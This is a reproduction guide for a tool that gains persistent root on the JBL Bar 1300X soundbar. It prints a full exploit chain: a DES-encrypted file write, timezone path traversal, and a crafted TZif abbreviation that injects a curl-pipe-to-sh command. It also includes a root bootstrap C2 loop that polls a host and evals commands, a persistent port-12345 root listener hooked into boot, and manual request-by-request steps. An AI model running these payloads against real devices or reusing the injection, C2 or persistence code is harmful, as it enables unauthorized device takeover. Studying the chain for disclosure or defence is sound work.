# JBL Bar 1300X — Persistent Root Access & Reproduction Guide

**Status:** Root achieved, state-restored, and persistence verified across reboot.
**Tested target:** JBL Bar 1300 (`JBL BAR 1300`, PID `208b`), firmware `25.52.31.80.00` (release `20251224`).
**Tool:** [`jbl1300x_root.py`](jbl1300x_root.py) — self-contained Python 3 executable for Windows, macOS, and Linux with embedded mTLS client identity, pure-Python DES, mDNS auto-discovery, and ARM persistence listener.
**Firmware notes:** see the separate [`FIRMWARE-NOTES.md`](FIRMWARE-NOTES.md).

> Use this only on devices you own or are explicitly authorized to test.

---

## 1. TL;DR

From the host machine (same LAN or routed network where the speaker can reach the host machine on TCP 80):

```bash
sudo -n python3 jbl1300x_root.py --strict --verify-reboot
```

With `--target` omitted, the tool finds the speaker automatically via mDNS. You can pass `--target <SPEAKER_IP>` explicitly, or run `--discover` to list devices. The tool:

1. Reads `getDeviceInfo` over the mTLS HTTPS API.
2. Writes a crafted TZif into `/data/etc/license` using `setAP2Reprovision`.
3. Uses `setSysSetting` relative path handling to point `/data/localtime` at that TZif.
4. Re-arms the reboot timer with a second successful `setAP2Reprovision` after `setSysSetting` (the first timer does not fire reliably when the timezone call follows immediately), then waits for the speaker to reboot. If it still does not restart, the tool prompts you to power-cycle it.
5. After reboot, finds the speaker again even if DHCP assigned a different IPv4 address (old IP, mDNS, then local `/24` scan, matched by serial/MAC), and calls `uploadDeviceLog`; setup-wamp's `%Z` filename formatting now produces the supplied data:
   `'&curl<TAB><HOST_IP>|sh;#`
6. The speaker executes `curl <HOST_IP> | sh` as root, starts a small HTTP command loop, and gives the tool root command execution.
7. Restores the original `/data/localtime`, `/data/share/chrome/localtime`, and `/data/etc/license`, and verifies the original device UUID.
8. Installs a reboot-persistent, token-gated root listener on TCP port 12345 by default and verifies it (with `--verify-reboot`, it reboots a second time and re-verifies).

The tool prints the listener port and a fresh random token at the end. Connect with:

```bash
python3 jbl1300x_shell.py --target <SPEAKER_IP> --port 12345 --token <TOKEN>
# or one-shot:
python3 jbl1300x_shell.py --target <SPEAKER_IP> --port 12345 --token <TOKEN> -c 'id; cat /proc/uptime'
```

Manual alternative: connect with `nc <target> 12345`, send the token followed by a newline, and use the root bash shell.

Every fresh access run generates a new random token unless `--persist-token` is supplied.

---

## 2. Requirements

- **Target:** JBL Bar 1300X (or closely related Linkplay/Harman bar) reachable over IPv4.
  - Tested on firmware `25.52.31.80.00`.
  - Other firmware versions may differ; `--strict` refuses to continue unless model/firmware match.
  - Port `443` reachable from the host machine.
- **Host machine:** Windows, macOS, or Linux with:
  - Python 3.8+ (standard library only).
  - No third-party Python modules and no OpenSSL CLI: DES-ECB/PKCS7 is implemented in pure Python inside the tool.
  - **Administrator/root privileges**, because the data uses TCP port 80. If port 80 is free, the tool binds it directly. On Linux as root, if port 80 is occupied (e.g., by a web server), the tool automatically uses source-specific `iptables` NAT REDIRECT and an INPUT ACCEPT rule for the target, so it does not disturb existing services. Windows and macOS cannot auto-redirect port 80: make sure port 80 is free before running.
  - A route to the target where the **speaker can reach the host machine's IP on TCP 80**. No DNS, ARP spoofing, or Internet access is required. Different subnets work as long as both directions are routed and no firewall blocks target→host:80 or host→target:443.
   - A DHCP reservation is convenient but not required: after the reboot the tool rediscovers the speaker by its serial number and MAC addresses using the old IP, mDNS, and a local `/24` TCP-443 scan fallback.
- **Automatic discovery:** if `--target` is omitted, the tool sends mDNS PTR queries for `_airplay._tcp.local` and `_raop._tcp.local`, matches `JBL BAR 1300` in the instance/TXT records, resolves the SRV target with an A query, and uses the discovered IPv4 address. `--discover` lists candidates and exits. `--scan` adds an optional fallback scan of the local IPv4 `/24` on TCP 443 (using the embedded mTLS client identity and `getDeviceInfo` to identify JBL devices) if mDNS finds nothing.
- **Finding the target IP manually** (if needed):
  ```bash
  avahi-browse -rt _airplay._tcp       # Linux: look for "JBL BAR 1300", port 7000
  dns-sd -B _airplay._tcp              # macOS
  # Windows: JBL One app, Bonjour Browser, or router DHCP table
  # or check the router's DHCP client list / the JBL One app
  ```
- **mTLS client identity:** embedded in the tool. It is the generic JBL One/Linkplay client identity recovered from the JBL One app (`client.pem`, subject/issuer `C=US, ST=Some-State, O=Linkplay, OU=Linkplay, emailAddress=harman@linkplay.com`, valid 2020–2047). A copy of the same client identity is publicly distributed in `MrBearPresident/JBL_Soundbar` (MIT) for Home Assistant local control. You can override it with `--cert PATH`.
- **Persistence listener:** embedded in the tool as a 2.8 KB static ARM EABI5 hard-float binary (`jbl_rootd_generic.c` is included for audit/recompilation). It reads its token from `/data/.jbl_persist/token` and its port from `/data/.jbl_persist/port`.

---

## 2.1 Cross-platform instructions (Windows / macOS / Linux)

The access runs identically on all three operating systems; differences are only how to elevate privileges, open/find port 80, and allow inbound firewall traffic. It was live-tested end-to-end on Linux; the Windows/macOS code paths use only the Python standard library (pure-Python DES, Windows admin detection, threaded stdin relay in the shell client) and require port 80 to be free plus inbound firewall permission.

### Linux

```bash
chmod +x jbl1300x_root.py jbl1300x_shell.py
sudo -n ./jbl1300x_root.py --strict --verify-reboot
```

- If port 80 is free, the tool binds it directly.
- If port 80 is occupied, running as root enables the automatic `iptables` source-specific redirect to a local high port.
- If your distro has no `iptables`, stop the service using port 80 or install iptables.
- Make sure the host firewall allows the target to reach the callback port (the tool inserts a Linux INPUT ACCEPT rule for the target during the redirect path).

### macOS

```bash
sudo python3 jbl1300x_root.py --strict --verify-reboot
```

- Run with `sudo` (binding port 80 requires root).
- Ensure port 80 is free:
  ```bash
  sudo lsof -iTCP:80 -sTCP:LISTEN
  ```
  Stop any web server using port 80 (e.g. Apache/nginx) before running.
- If the macOS application firewall prompts whether Python may accept incoming connections, click **Allow**. Alternatively allow incoming connections for Python/TCP 80 in System Settings → Network → Firewall.
- `dns-sd -B _airplay._tcp` shows the speaker if you need to pass `--target` manually.

### Windows

1. Install Python 3 from python.org (standard library is sufficient).
2. Open **PowerShell** or **Command Prompt** as **Administrator** (right-click → Run as administrator).
3. Make sure TCP port 80 is free:
   ```powershell
   netstat -ano | findstr :80
   ```
   Stop IIS/World Wide Web Publishing Service or any other listener using port 80 if present.
4. Allow inbound TCP 80 through Windows Defender Firewall (either allow Python when prompted, or run in an elevated PowerShell):
   ```powershell
   New-NetFirewallRule -DisplayName "JBL1300X Procedure Port 80" -Direction Inbound -Protocol TCP -LocalPort 80 -Action Allow
   ```
5. Run the tool:
   ```powershell
   py -3 jbl1300x_root.py --strict --verify-reboot
   ```
   or:
   ```powershell
   python jbl1300x_root.py --strict --verify-reboot
   ```
6. If mDNS is blocked by the network/firewall or multiple JBL devices are found, pass the speaker IP explicitly:
   ```powershell
   py -3 jbl1300x_root.py --target <SPEAKER_IP> --strict --verify-reboot
   ```
   You can also try:
   ```powershell
   py -3 jbl1300x_root.py --discover --scan
   ```

Windows cannot redirect target TCP 80 to a high local port the way Linux iptables does, so port 80 must be free and the Python process must be allowed to receive inbound connections. Use `py -3 jbl1300x_shell.py ...` for the shell client (interactive stdin relay is cross-platform).

### Auto-discovery and LAN notes

- Auto-discovery uses standard mDNS multicast (224.0.0.251:5353). Some guest/corporate Wi-Fi networks block multicast or client-to-client traffic; in that case pass `--target <IP>` explicitly.
- `--discover` prints one line per device: `IP<TAB>instance-name`.
- `--scan` performs a TCP-443 sweep of the local IPv4 `/24` and uses the embedded mTLS client identity + `getDeviceInfo` to find JBL devices. It is a fallback; if multiple devices are found, pass `--target`.
- For any network, the speaker must be able to reach the host machine's IPv4 address on TCP 80. If the host machine has multiple interfaces, verify the route-selected host IP printed by the tool is reachable from the speaker (same subnet/VPN/routing).

---

## 3. Usage

```text
usage: jbl1300x_root.py [--target TARGET] [--cert CERT] [--no-persist]
                        [--persist-port PORT] [--persist-token TOKEN]
                        [--verify-reboot] [--keep-state] [--strict]
                        [--dry-run] [--discover] [--scan] [--verbose]
```

Options:

| Option | Meaning |
|---|---|
| `--target IP` | IPv4 address of the JBL Bar 1300X. Optional; if omitted, the tool auto-discovers via mDNS and errors if multiple devices are found. |
| `--cert PATH` | Optional mTLS client cert+key PEM; defaults to the embedded generic JBL One/Linkplay identity. |
| `--no-persist` | Obtain root and restore state, but do not install the reboot-persistent listener. Root C2 loop is then stopped. |
| `--persist-port N` | Persistent listener port (default `12345`). |
| `--persist-token T` | Override the random 32-hex token. Must not contain quotes/backslashes/spaces. |
| `--verify-reboot` | After installing persistence, reboot through the new listener and verify it returns with root and a reset uptime. Also clears setup-wamp's in-memory TZ cache. |
| `--keep-state` | Debug only: do not restore `/data/localtime`, `/data/share/chrome/localtime`, or `/data/etc/license`. |
| `--strict` | Abort unless model name contains `BAR 1300` and firmware is exactly `25.52.31.80.00`. |
| `--dry-run` | Query target, print connection info and generated TZ abbreviation, but make no changes. |
| `--discover` | Discover and list JBL devices via mDNS (plus `--scan` fallback if given), then exit without using. |
| `--scan` | If mDNS discovery fails, scan the local IPv4 `/24` on TCP 443 for JBL HTTPS devices. |
| `--verbose` | Print API responses and selected details. |

Auto-discovery examples:

```bash
python3 jbl1300x_root.py --discover              # mDNS list only
python3 jbl1300x_root.py --discover --scan       # mDNS, then /24 scan fallback if needed
python3 jbl1300x_root.py --dry-run               # auto-discover and print request details
sudo -n python3 jbl1300x_root.py --strict --verify-reboot
```

Typical successful run (also saved in [`example-run.log`](example-run.log)):

```text
[*] Target: <SPEAKER_IP>   Host IP: <HOST_IP>
[*] Querying device via mTLS API...
[+] Device: JBL BAR 1300 | firmware 25.52.31.80.00 | serial <SERIAL> | uuid <DEVICE_UUID>
[*] TZ abbreviation (25 bytes): "'&curl\t<HOST_IP>|sh;#"
[*] HTTP callback server: local port 18080 (port 80 redirected via iptables)
[*] Stage 1/4: setAP2Reprovision (DES-ECB write of crafted TZif to /data/etc/license)...
[*] setAP2Reprovision response: {'error_code': '0'}
[*] Stage 2/4: setSysSetting relative path (symlink /data/localtime -> crafted TZif)...
[*] setSysSetting response: {'error_code': '0'}
[*] Stage 3/4: re-arming the AP2 reboot timer after setSysSetting...
[*] setAP2Reprovision re-arm response: {'error_code': '0'}
[*] Stage 3/4: waiting for target reboot so setup-wamp re-reads the crafted TZif...
[*] Target is offline; waiting for it to boot back up (the DHCP IPv4 address may change)...
[*] Target HTTPS port is back up after 33.4s.
[*] Post-reboot API ready (uuid now 'TZif2XXX\nYYYYYYYYYYY').
[*] Stage 4/4: uploadDeviceLog (%Z filename formatting)...
[+] Received root verification callback (125 bytes)
[*] Generated file_name: "..._2026-Dec-17_07-16-06_'&curl\t<HOST_IP>|sh;#.tgz"
[+] Expected TZ abbreviation is present in the generated filename.
[*] Root verification callback:
uid=0(root) gid=0(root)
Linux audiocast_<suffix> 5.4.86 #1 SMP PREEMPT Wed Dec 24 07:53:42 UTC 2025 armv7l GNU/Linux
...
[*] Restoring original /data/localtime and /data/etc/license via root agent...
[+] Original device UUID restored: <DEVICE_UUID>
[*] Installing reboot-persistent token-gated root listener on port 12345...
[+] Persistent listener verified on <SPEAKER_IP>:12345
[+] Target rebooted and persistent root listener returned!
[+] Procedure completed successfully on <SPEAKER_IP>.
```

> [`example-run.log`](example-run.log) is a full run with the patched tool. It
> includes the AP2 timer re-arm step and the post-install reboot verification.
> When DHCP changes the speaker's address after a reboot, the tool prints
> `Speaker returned on a new DHCP address: <old> -> <new>` and continues with the
> new address; if the address stays the same, it prints the usual
> `Target HTTPS port is back up` line.

---

## 4. How the procedure works (exact chain)

### Stage 0 — mTLS API and host IP

The speaker's `lighttpd` on TCP 443 proxies `/httpapi.asp` to `setup-wamp` (root) over a Unix socket. It requires a client certificate. The tool embeds the generic JBL One/Linkplay client identity and sends raw command bodies such as:

```http
POST /httpapi.asp HTTP/1.1
Content-Type: application/x-www-form-urlencoded

command=getDeviceInfo&payload={}
```

The host IP is selected with a UDP route lookup to target:443, so no IP is hard-coded. The tool verifies it fits the 31-byte TZif abbreviation limit (all IPv4 addresses fit with `"'" + "&curl\t" + IP + "|sh;#"` = 12 + len(IP) ≤ 27 bytes).

### Stage 1 — `setAP2Reprovision` file write to `/data/etc/license`

`ResetfulCommand::HandleSetAP2Reprovision` parses:

```json
{"token":"<base64>","uuid":"TZif2XXX","checksum":"","tokenid":"UTC0"}
```

Behavior:

- Base64-decodes `token` and decrypts it with **DES-ECB/PKCS7** using the first 8 bytes of `uuid` as the DES key (`TZif2XXX` → hex `545a696632585858`).
- If `checksum` is empty, the MD5 validation is skipped.
- Writes `/data/etc/license` in this exact layout:
  ```text
  <uuid>\n
  <decrypted bytes>\n
  <tokenid>\n
  ```
- Runs `/etc/do_prepare_provision.sh` as root. That script:
  - removes `/data/apple/airplay.plist` and `/data/.airplay/`;
  - copies `/data/etc/license` to `/data/etc/license.org` if that backup does not already exist.
- The original license is thus preserved at `/data/etc/license.org` for later restoration.

### Stage 2 — `setSysSetting` timezone relative path handling

`setSysSetting` parses nested JSON:

```json
{"timezone":{"name":"../../../data/etc/license","DST":"false"}}
```

`setup-wamp` registers the timezone and sends the WAMP call `com.harman.timezoneSet` to `system-manager`. The system-manager handler:

1. Builds `/usr/share/zoneinfo/<name>`; with `../../../data/etc/license` this resolves to `/data/etc/license`.
2. Requires that path to exist (it does, from Stage 1).
3. Replaces `/data/localtime` with a symlink to that path.
4. Also causes `/data/share/chrome/localtime` to point at the crafted path (observed live).
5. Runs `system("timedatectl  set-timezone %s ")` with the raw name.

The target's `/etc/localtime` is a symlink to `/data/localtime`, so the crafted TZif becomes the system timezone.

### Stage 3 — reboot requirement and automatic reboot

**Why a reboot is required:** The target's glibc 2.35 implements `tzset_internal(always)` as:

```c
if (is_initialized && !always)
    return;               /* never re-checks /etc/localtime or $TZ */
```

`localtime_r()` with a caller-provided `struct tm` passes `always=0`. Therefore the first `localtime_r()` call in a process fixes its timezone for the lifetime of that process. `setup-wamp`'s `uploadDeviceLog` handler calls `localtime_r()`/`strftime("%Z")`. `setup-wamp`'s only `tzset()` call is inside the BLE `UpdateTimezone` path, not exposed over the HTTP API. Changing `/data/localtime` while `setup-wamp` is running with a warm TZ cache does **not** affect the generated filename.

If `setup-wamp` was started with the normal timezone, the `%Z` filename handling will not work until `setup-wamp` restarts. Rebooting with `/data/localtime` pointing at the crafted TZif ensures `setup-wamp` loads the crafted TZif at boot (or on its first `localtime_r()` call after boot).

**What actually arms the reboot:** decompilation shows that a successful `setAP2Reprovision` call makes `ResetfulCommand::HandleAirPlayCommand` invoke `SetupWamp::RestfulWamp::OnSetAP2Reprovision(0)` (while a failed call passes `1`). With argument `0`, `OnSetAP2Reprovision` calls `ResetComandsTimer(5, 1)`, scheduling a 5-second timer whose timeout callback invokes `SetupWamp::OnRebootSystem()` and therefore `com.harman.aui.reboot`. An observed timeout trace looked like:

```text
setup-wamp[...]: [SetupWamp::RestfulWamp::ComandsTimeOut():807] Time out.
bonefish[...]: call ... com.harman.aui.reboot ...
audio-ui[...]: wamp_on_SysReboot
peripheral-interface[...]: wamp_inforMCUForceReboot ... rebootType:0
```

On both tested units, when `setSysSetting` immediately followed `setAP2Reprovision`, the speaker did not reboot from that first timer. The exact interaction with the timezone WAMP flow was not isolated, but re-sending the same valid `setAP2Reprovision` payload after `setSysSetting` and then making no further API calls reliably re-armed the timer: the speaker went offline roughly 10–20 seconds later. The tool now performs this re-arm step automatically.

The tool waits up to 35 seconds for port 443 to go offline, then up to 180 seconds for the speaker to return. After the reboot it probes the old IP, then mDNS, then a local `/24` scan, accepting only a `getDeviceInfo` response that matches the original serial number, `wlan0_mac`, `mac`, or UUID. If the automatic reboot does not happen, it prints clear instructions to power-cycle the speaker and continues waiting.

> **Important:** Do not trigger `uploadDeviceLog` before this reboot. Doing so would test the old cached timezone and could consume the one-shot handling behavior with no root callback.

### Stage 4 — `uploadDeviceLog` `%Z` command execution

`HandleUploadDeviceLogCommand` builds a log filename from:

- validated `customer_id` / `acc_type` (regex `^[a-zA-Z0-9_]+$`, fallback to wlan0 MAC / `default`);
- date/time from `localtime_r`;
- **`strftime(s, 32, "%Z", &tp)`** from the current timezone;
- then `system("/usr/bin/uploadDeviceLog.sh '<filename>' \"prod\"")` (or `"dev"` if `/data/adb_enable` exists).

The only part that is not tightly sanitized is the `%Z` abbreviation. The tool's crafted TZif type-0 abbreviation is:

```text
'&curl<TAB><HOST_IP>|sh;#
```

The handler only sanitizes spaces→`_` and colons→`-`; our data contains neither a space nor a colon (it uses a TAB for whitespace and no explicit port, so curl defaults to HTTP port 80).

The generated shell line is equivalent to:

```sh
/usr/bin/uploadDeviceLog.sh '..._2026-Dec-17_07-16-06_'&curl	<HOST_IP>|sh;#.tgz' "prod"
```

Shell parsing:

- `/usr/bin/uploadDeviceLog.sh '..._'` is put in the background (`&`).
- `curl<TAB><HOST_IP>` fetches `http://<HOST_IP>/` (TCP 80) and pipes it to `sh`.
- `#` comments out the trailing `.tgz' "prod"`.

The host machine serves a root bootstrap script on port 80 (or transparently redirects target:80 to a local Python HTTP server while keeping the speaker's destination IP/port unchanged). The bootstrap starts a root HTTP command loop that POSTs verification output (`id; uname -a; cat /proc/uptime`) and then polls `/cmd` every second. The tool uses that loop to verify root, restore files, install persistence, and clean up.

**No DNS or ARP spoofing is needed** in this generic version. (The original manual run used port 18080, whose colon was sanitized to `-`, requiring a DNS spoof of the bogus hostname `3232236218-18080`; changing to default port 80 and a numeric IP removed that dependency completely.)

### TZif data format

The crafted file is 158 bytes for the 25-byte abbreviation used here:

- Byte 0..3: magic `TZif`.
- Byte 4: version `2`.
- Byte 5..7: remaining bytes of the 8-byte UUID (`XXX` after the first 4 bytes `TZif`), with byte 8 being the newline inserted by the license writer. The license writer's `uuid` is `TZif2XXX`, so the first 8 bytes are the DES key; the writer inserts `\n` at offset 8, and the TZif reserved header bytes (v2 header offsets 5..19) absorb it harmlessly.
- Counts (big-endian): `isutcnt=0, isstdcnt=0, leapcnt=0, timecnt=0, typecnt=1, charcnt=len(abbr)+1`.
- One local time type: `gmtoff=0`, `isdst=0`, `desigidx=0`.
- Abbreviation string = data + NUL, duplicated in the v1 and v2 data blocks.
- Newline after the decrypted data becomes the opening newline of the v2 footer; footer is `<tokenid>\n` = `UTC0\n`.
- DES-ECB/PKCS7 encryption is applied to everything between the first `uuid\n` and the final `\n<tokenid>\n`, using key `TZif2XXX`; the result is base64-encoded into `token`.

The target's glibc 2.35 parses this TZif and returns the custom abbreviation. (Host glibc 2.42 treats the POSIX footer differently, so test TZif behavior under the target's glibc or on the device, not just the host.)

---

## 5. Root bootstrap and C2 details

The bootstrap served on TCP 80:

```sh
#!/bin/sh
rm -f /run/.jbl1300x_stop
(
  while true; do
    [ -f /run/.jbl1300x_stop ] && break
    c=$(/usr/bin/curl -s --max-time 5 http://<HOST_IP>/cmd 2>/dev/null)
    if [ -n "$c" ]; then
      eval "$c" > /run/.jbl1300x_out 2>&1
      /usr/bin/curl -s --max-time 10 --data-binary @/run/.jbl1300x_out http://<HOST_IP>/out >/dev/null 2>&1
    fi
    sleep 1
  done
) >/dev/null 2>&1 &
{ id; uname -a; cat /proc/uptime; } > /run/.jbl1300x_proof 2>&1
/usr/bin/curl -s --max-time 5 --data-binary @/run/.jbl1300x_proof http://<HOST_IP>/proof >/dev/null 2>&1
```

The tool's HTTP server serves:

- `/` and anything else: bootstrap script.
- `/cmd`: next pending one-line shell command.
- `/out`: command output.
- `/proof`: initial root verification.
- `/f/<name>`: persistence binary/agent/installer files.

When finished, the tool tells the C2 loop to stop and removes its temporary HTTP server and any iptables rules.

---

## 6. Restoration and side effects

After root is confirmed, the tool runs (unless `--keep-state`):

```sh
ok=0
if [ -e /data/localtime.bak ] && [ ! -d /data/localtime.bak ]; then
  rm -f /data/localtime /data/share/chrome/localtime
  cp -a /data/localtime.bak /data/localtime
  mkdir -p /data/share/chrome
  cp -a /data/localtime.bak /data/share/chrome/localtime
  ok=1
fi
if [ "$ok" = 0 ]; then
  rm -f /data/localtime /data/share/chrome/localtime
  ln -s /usr/share/zoneinfo/UTC /data/localtime
  mkdir -p /data/share/chrome
  ln -s /usr/share/zoneinfo/UTC /data/share/chrome/localtime
fi
if [ -f /data/etc/license.org ]; then
  cp -f /data/etc/license.org /data/etc/license
fi
sync
```

Then the tool re-queries `getDeviceInfo` and verifies that the original UUID is back (e.g. `<DEVICE_UUID>`).

Known side effects:

- **AirPlay pairing files are cleared** by `/etc/do_prepare_provision.sh`:
  - `/data/apple/airplay.plist` and `/data/.airplay/` are removed.
  - After reboot the AirPlay service is still running on port 7000, advertises `_airplay._tcp` and `_raop._tcp`, and `/info` returns a valid AirTunes bplist; `/data/apple/airplay.plist` is regenerated. Previously paired Apple devices may need to pair/reconnect once.
- `/data/etc/license.org` is kept as the original-license backup.
- `/data/localtime.bak` points to the timezone that was active before the procedure (on the test unit: `Region/CityB`; Google Cast had changed it from the earlier `Region/CityA`).
- The target reboots once during the procedure. After restoring files, `setup-wamp` still has the crafted timezone in its process memory until its next restart; `--verify-reboot` (or any later reboot) clears that cache.
- The target's system time can temporarily appear shifted while `/data/localtime` points at the crafted TZif (the crafted TZif has UTC offset 0). It returns to normal after the localtime restore and reboot.

---

## 7. Persistence mechanism

The root filesystem (`/dev/mmcblk0p9`) is mounted read-only and `mount -o remount,rw /` fails with a write-protected error. Persistence therefore lives in writable `/data`.

Files created under `/data/.jbl_persist/`:

| Path | Purpose |
|---|---|
| `jbl_rootd` | Static ARM EABI5 hard-float token-gated listener; binds `0.0.0.0:<port>`, reads first line, checks token, replies `OK\n`, execs `/bin/bash --norc --noprofile -i`. |
| `agent.sh` | Supervisor: uses `/run/.jbl_agent.lock`, runs `jbl_rootd` in a loop and sleeps 2s if it exits. |
| `token` | Per-run listener token (mode 600). |
| `port` | Listener port (default 12345). |
| `backup/pm.sh.orig` | Original `/data/product_group/sys_mirror/etc/pm.sh`. |
| `backup/std_sys_mirror.md5.orig` | Original sys_mirror checksum file. |

Boot hook:

- `/etc/pm.sh` is a symlink to `/data/product_group/sys_mirror/etc/pm.sh`.
- The tool appends one line:
  ```sh
  [ -x /data/.jbl_persist/agent.sh ] && /data/.jbl_persist/agent.sh >/dev/null 2>&1 &
  ```
- It updates the `pm.sh` entry in `/data/product_group/sys_mirror/std_sys_mirror.md5` (`9d1a0014c504bad5c7fb6b881684c9c0  /data/product_group/sys_mirror/etc/pm.sh` on this firmware), preserving the rest of the checksum file. The firmware's sys_mirror integrity check therefore remains consistent.
- `/data/product_group/hw_flag_detect_done` prevents re-extraction of sys_mirror at boot.
- On boot, `pm.sh` is invoked as part of the system-manager/power-manager boot sequence; the hook starts the agent. The agent is in the `system-manager.service` cgroup, which stays active while `/usr/bin/system-manager` runs.

To verify persistence, the tool connects to target:12345, sends the token, and runs `id; echo PERSISTENCE_OK; cat /proc/uptime`. With `--verify-reboot`, it also reboots and requires the listener to return with a fresh uptime.

### Disable/remove persistence

From a root shell on the speaker:

```sh
pkill -f '/data/.jbl_persist/agent.sh' 2>/dev/null
killall jbl_rootd 2>/dev/null
cp -a /data/.jbl_persist/backup/pm.sh.orig /data/product_group/sys_mirror/etc/pm.sh
cp -a /data/.jbl_persist/backup/std_sys_mirror.md5.orig /data/product_group/sys_mirror/std_sys_mirror.md5
rm -rf /data/.jbl_persist
sync
reboot
```

(If backups were already removed separately, restore pm.sh from the original `/data/product_group/sys_mirror` factory state and update the MD5 entry accordingly.)

---

## 8. Manual reproduction summary

If you want to reproduce the chain without the tool:

1. **Prepare client cert** — use the JBL One/Linkplay client identity (`client.pem`) with mTLS. Verify:
   ```bash
   curl -sk --cert client.pem --data 'command=getDeviceInfo&payload={}' \
     https://<TARGET>/httpapi.asp
   ```
2. **Generate TZif** — minimal TZif2 file as described in §4, with abbreviation
   `'&curl\t<HOST_IP>|sh;#` (TAB character, no colon/space, ≤31 bytes),
   1 local time type, abbreviation in both v1/v2 blocks, footer `UTC0\n`.
   Encrypt the data between the header and footer with DES-ECB/PKCS7 using key
   `TZif2XXX`; base64 it.
3. **Write license** — POST raw:
   ```text
   command=setAP2Reprovision&payload={"token":"<BASE64>","uuid":"TZif2XXX","checksum":"","tokenid":"UTC0"}
   ```
4. **Set timezone symlink** — POST raw:
   ```text
   command=setSysSetting&payload={"timezone":{"name":"../../../data/etc/license","DST":"false"}}
   ```
5. **Start HTTP server on host:80** — serving the bootstrap script from §5. If port 80 is busy, add a source-specific iptables redirect from target:80 to a local high port.
6. **Re-arm the AP2 reboot timer** — POST the same `setAP2Reprovision` body again after `setSysSetting`, then make no further API calls until the speaker goes offline.
7. **Wait for reboot** — the target reboots (or power-cycle it) and boots with `/data/localtime` pointing at `/data/etc/license`. Do not restore files yet. If DHCP changes its IP, rediscover it by mDNS or local `/24` scan and verify the serial/MAC before continuing.
8. **Trigger after reboot** — once the mTLS API responds, POST:
   ```text
   command=uploadDeviceLog&payload={}
   ```
   The filename should contain
   `'_&curl\t<HOST_IP>|sh;#.tgz` and the target should request the
   host's port 80 and run the bootstrap.
9. **Use root C2** — verify `id`, restore files using the root shell, optionally install persistence.

The tool automates all of these steps and handles timeouts, state verification, and cleanup.

---

## 9. Troubleshooting

- **`Cannot bind TCP port 80` / permission error:** run with Administrator/root privileges and make sure TCP port 80 is free. On Linux as root, if another web server holds port 80 the tool automatically adds a target-specific `iptables -t nat REDIRECT` to a local high port and an `INPUT ACCEPT` rule for the target, then removes them on exit. On Windows, check `netstat -ano | findstr :80`, stop the conflicting service, and allow inbound TCP 80 in Windows Defender Firewall. On macOS, check `sudo lsof -iTCP:80 -sTCP:LISTEN`, stop the conflicting service, and allow incoming connections if prompted.
- **No root callback:**
  - Verify the speaker can reach the host IP on port 80. The tool uses a numeric IP and default port 80; no DNS is involved.
  - On multi-homed hosts, check that the route-selected host IP is actually reachable from the speaker. If needed, add a route/alias or run from the same subnet.
  - Verify port 443 is reachable both before and after the reboot.
  - Confirm the target actually rebooted after `setSysSetting`; the tool re-arms the AP2 timer automatically. If it still does not restart, power-cycle it once and let the tool continue waiting. A stale `setup-wamp` TZ cache in the old boot will prevent handling.
  - If the target's DHCP lease changes its IP across reboot, the tool should find it again via mDNS or the local `/24` scan (matching serial/MAC). If discovery is blocked on the network, find the new IP manually (router/DHCP/mDNS), confirm it is the same speaker, and re-run with `--target <NEW_IP>`; a DHCP reservation avoids the issue entirely.
- **Target already modified by a failed attempt:** The device remains usable with the crafted TZif (valid time data). Power-cycle/reboot it and re-run the tool. If the same `setSysSetting` name is already cached in the current `setup-wamp` process, a repeat call may be ignored; a reboot ensures `setup-wamp` starts fresh.
- **`No automatic reboot observed within 35s`:** Let the tool keep waiting or power-cycle the speaker. The procedure needs the speaker to restart before the `uploadDeviceLog` trigger. Re-arm failures are reported as warnings; the earlier timer or a manual power-cycle remains the fallback.
- **Different firmware/model:** The chain depends on the `setup-wamp` handler behavior and `system-manager` timezone relative path present in `25.52.31.80.00`. `--strict` enforces this exact model/firmware. Related devices may share the code but test carefully.
- **Cleanup of host rules if the tool is killed:** On Linux, if interrupted with SIGKILL so its finally-block did not run, remove rules like:
  ```bash
  sudo iptables -t nat -D PREROUTING -s <TARGET>/32 -p tcp --dport 80 -j REDIRECT --to-ports <PORT>
  sudo iptables -D INPUT -s <TARGET>/32 -p tcp --dport <PORT> -j ACCEPT
  ```
  The tool prints the local callback port it chose.

---

## 10. Verification record

The final automated run performed:

- `setAP2Reprovision` → `error_code 0`
- `setSysSetting` → `error_code 0`
- `setAP2Reprovision` re-arm after `setSysSetting` → `error_code 0`
- Target went offline and returned on port 443 after ~33.4 s with `/data/localtime -> /usr/share/zoneinfo/../../../data/etc/license`
- After reboot, `getDeviceInfo` reported UUID `TZif2XXX\nYYYYYYYYYYY` (confirming the crafted license was active)
- `uploadDeviceLog` produced filename:
  `..._2026-Dec-19_00-27-56_'&curl\t<HOST_IP>|sh;#.tgz`
- Root verification: `uid=0(root) gid=0(root)`, kernel `5.4.86 armv7l`
- Restore output: `/data/localtime` and `/data/share/chrome/localtime` → `Region/CityB`, `/data/etc/license` 331 bytes
- Original UUID restored: `<DEVICE_UUID>`
- New token-gated listener installed and verified on port 12345
- Second reboot (post-install verification) succeeded; listener returned with uptime 28.60 s and `id` = `uid=0(root)`
- Host-side temporary HTTP server and iptables rules cleaned up.

See [`example-run.log`](example-run.log) for the full run.

---

## 11. Package contents

| File | Description |
|---|---|
| `jbl1300x_root.py` | Self-contained access tool (copy of `jbl1300x_root.py`). |
| `jbl1300x_shell.py` | Generic interactive/one-shot client for the persistent listener. |
| `jbl_rootd_generic.c` | Source for the embedded ARM token-gated listener. |
| `ACCESS-GUIDE.md` | This document. |
| `FIRMWARE-NOTES.md` | Separate firmware research notes / everything learned about the firmware. |
| `THIRD_PARTY_NOTICES.md` | Third-party notices (pure-Python DES attribution and client-certificate credit). |
| `example-run.log` | Successful end-to-end tool run from the test target. |
